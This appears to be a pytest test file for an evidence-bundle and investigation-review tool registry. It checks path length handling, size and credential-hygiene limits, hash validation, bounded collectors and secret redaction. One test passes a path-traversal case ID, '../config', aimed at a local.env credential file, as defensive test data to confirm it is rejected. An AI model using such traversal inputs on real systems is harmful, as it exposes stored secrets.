    case_id = "CASE-20260803-" + "L" * 60
    home_name_len = max(20, 210 - len(str(tmp_path)) - 82)
    runtime = RuntimePaths.from_home(tmp_path / ("h" * home_name_len))
    workspace = create_case_workspace(runtime, case_id, "Long Runtime Bundle", "Trace Lab")
    source = (
        workspace.case_dir_abs
        / "derived"
        / ("nested-" + "n" * 70)
        / ("artifact-" + "x" * 100 + ".json")
    )
    io_path(source).parent.mkdir(parents=True, exist_ok=True)
    io_path(source).write_text('{"evidence_ids": []}\n', encoding="utf-8")

    registry = InvestigationToolRegistry(runtime)
    outcome = registry.execute(
        "case_evidence_bundle_generate",
        "1.0.0",
        case_id,
        registry.validate("case_evidence_bundle_generate", "1.0.0", {}),
    )

    assert outcome.status.value == "completed"
    assert len(outcome.artifact_refs) == 3
    assert all(
        io_path(runtime.abs_from_rel(item.rel_path)).is_file()
        for item in outcome.artifact_refs
    )
    assert all("\\\\?\\" not in item.rel_path for item in outcome.artifact_refs)


@pytest.mark.parametrize(
    ("error", "expected_code"),
    [
        (
            EvidenceBundleLimitError(
                "bundle_copied_bytes_limit_exceeded",
                actual=49,
                limit=48,
            ),
            "bundle_copied_bytes_limit_exceeded",
        ),
        (
            EvidenceBundleHygieneError("credential-like artifact"),
            "bundle_credential_hygiene_rejected",
        ),
    ],
)
def test_registry_case_evidence_bundle_prewrite_rejection_is_durable_failed(
    case_runtime: RuntimePaths,
    monkeypatch: pytest.MonkeyPatch,
    error: Exception,
    expected_code: str,
):
    from app.services import investigation_tools

    monkeypatch.setattr(
        investigation_tools,
        "save_case_evidence_bundle",
        lambda *_args, **_kwargs: (_ for _ in ()).throw(error),
    )
    registry = InvestigationToolRegistry(case_runtime)

    outcome = registry.execute(
        "case_evidence_bundle_generate",
        "1.0.0",
        CASE_ID,
        registry.validate("case_evidence_bundle_generate", "1.0.0", {}),
    )

    assert outcome.status.value == "failed"
    assert outcome.error_code == expected_code
    assert outcome.details["content_type"] == "case_evidence_bundle_rejected"
    assert outcome.details["confirmed_fact"] is False
    assert outcome.evidence_refs == []
    assert outcome.artifact_refs == []
    assert outcome.audit_refs == []
    assert outcome.side_effects.model_dump() == type(outcome.side_effects)().model_dump()


def test_registry_filters_cross_case_missing_and_fake_hash_artifacts(
    case_runtime: RuntimePaths,
    monkeypatch: pytest.MonkeyPatch,
):
    from app.services import investigation_tools

    case_dir = case_runtime.case_dir(CASE_ID)
    valid_path = case_dir / "reports" / "valid.json"
    valid_path.parent.mkdir(parents=True, exist_ok=True)
    valid_path.write_text("valid", encoding="utf-8")
    cross_path = case_runtime.case_dir("CASE-OTHER") / "reports" / "cross.json"
    cross_path.parent.mkdir(parents=True, exist_ok=True)
    cross_path.write_text("cross", encoding="utf-8")
    import hashlib

    valid_sha = hashlib.sha256(valid_path.read_bytes()).hexdigest()
    cross_sha = hashlib.sha256(cross_path.read_bytes()).hexdigest()

    monkeypatch.setattr(
        investigation_tools,
        "save_investigation_review_artifact",
        lambda *_args, **_kwargs: {
            "json_rel_path": case_runtime.rel_to_home(valid_path).as_posix(),
            "json_sha256": valid_sha,
            "md_rel_path": case_runtime.rel_to_home(cross_path).as_posix(),
            "md_sha256": cross_sha,
            "extra": [
                {
                    "rel_path": f"cases/{CASE_ID}/reports/missing.json",
                    "sha256": "0" * 64,
                },
                {
                    "rel_path": case_runtime.rel_to_home(valid_path).as_posix(),
                    "sha256": "f" * 64,
                },
            ],
        },
    )
    registry = InvestigationToolRegistry(case_runtime)

    outcome = registry.execute(
        "investigation_review_generate",
        "1.0.0",
        CASE_ID,
        registry.validate("investigation_review_generate", "1.0.0", {}),
    )

    assert [item.rel_path for item in outcome.artifact_refs] == [
        case_runtime.rel_to_home(valid_path).as_posix()
    ]


def test_collectors_are_iterative_and_bounded(case_runtime: RuntimePaths):
    from app.services.investigation_tools import _collect_artifact_refs, _collect_evidence_refs

    deep: dict = {"evidence_id": "EV-DEEP"}
    for _ in range(1_100):
        deep = {"child": deep}
    huge = [{"evidence_id": f"EV-{index}"} for index in range(20_000)]

    assert _collect_evidence_refs(deep) == []
    assert len(_collect_evidence_refs(huge)) <= 100
    assert _collect_artifact_refs(case_runtime, CASE_ID, deep) == []


def test_tool_errors_bound_and_redact_configured_secret(case_runtime: RuntimePaths, monkeypatch: pytest.MonkeyPatch):
    secret = "portable-tool-error-secret"
    monkeypatch.delenv("MiniMax_API_KEY", raising=False)
    case_runtime.config_dir.mkdir(parents=True, exist_ok=True)
    (case_runtime.config_dir / "local.env").write_text(f"MiniMax_API_KEY={secret}\n", encoding="utf-8")
    registry = InvestigationToolRegistry(case_runtime)

    with pytest.raises(ToolNotFound) as exc_info:
        registry.validate(secret + ("x" * 1_000), "MiniMax_API_KEY=rotated", {})

    detail = str(exc_info.value)
    assert secret not in detail
    assert "rotated" not in detail
    assert len(detail) < 600


def test_artifact_validation_rejects_traversal_case_id(
    case_runtime: RuntimePaths,
    monkeypatch: pytest.MonkeyPatch,
):
    from app.services import investigation_tools

    local_env = case_runtime.config_dir / "local.env"
    local_env.parent.mkdir(parents=True, exist_ok=True)
    local_env.write_text("portable config", encoding="utf-8")
    import hashlib

    digest = hashlib.sha256(local_env.read_bytes()).hexdigest()
    monkeypatch.setattr(
        investigation_tools,
        "save_investigation_review_artifact",
        lambda *_args, **_kwargs: {
            "json_rel_path": case_runtime.rel_to_home(local_env).as_posix(),
            "json_sha256": digest,
        },
    )
    registry = InvestigationToolRegistry(case_runtime)

    outcome = registry.execute(
        "investigation_review_generate",
        "1.0.0",
        "../config",
        registry.validate("investigation_review_generate", "1.0.0", {}),
    )

    assert outcome.artifact_refs == []


def test_collectors_do_not_materialize_wide_mapping(case_runtime: RuntimePaths):
    from app.services import investigation_tools

    class CountingDict(dict):
        yielded = 0

        def items(self):
            for item in super().items():
                self.yielded += 1
                yield item

    wide = CountingDict({f"key-{index}": {"evidence_id": f"EV-{index}"} for index in range(20_000)})

    investigation_tools._collect_evidence_refs(wide)

    assert wide.yielded <= investigation_tools.MAX_COLLECTOR_NODES


def test_duplicate_artifact_refs_do_not_consume_unique_ref_budget(case_runtime: RuntimePaths):
    from app.services import investigation_tools
    import hashlib

    case_dir = case_runtime.case_dir(CASE_ID)
    first = case_dir / "reports" / "first.json"
    unique = case_dir / "reports" / "unique.json"
    first.parent.mkdir(parents=True, exist_ok=True)
    first.write_text("first", encoding="utf-8")
    unique.write_text("unique", encoding="utf-8")
    first_ref = {
        "rel_path": case_runtime.rel_to_home(first).as_posix(),
        "sha256": hashlib.sha256(first.read_bytes()).hexdigest(),
    }
    unique_ref = {
        "rel_path": case_runtime.rel_to_home(unique).as_posix(),
        "sha256": hashlib.sha256(unique.read_bytes()).hexdigest(),
    }
    payload = [*([first_ref] * 150), unique_ref]

    refs = investigation_tools._collect_artifact_refs(case_runtime, CASE_ID, payload)

    assert [ref.rel_path for ref in refs] == [first_ref["rel_path"], unique_ref["rel_path"]]
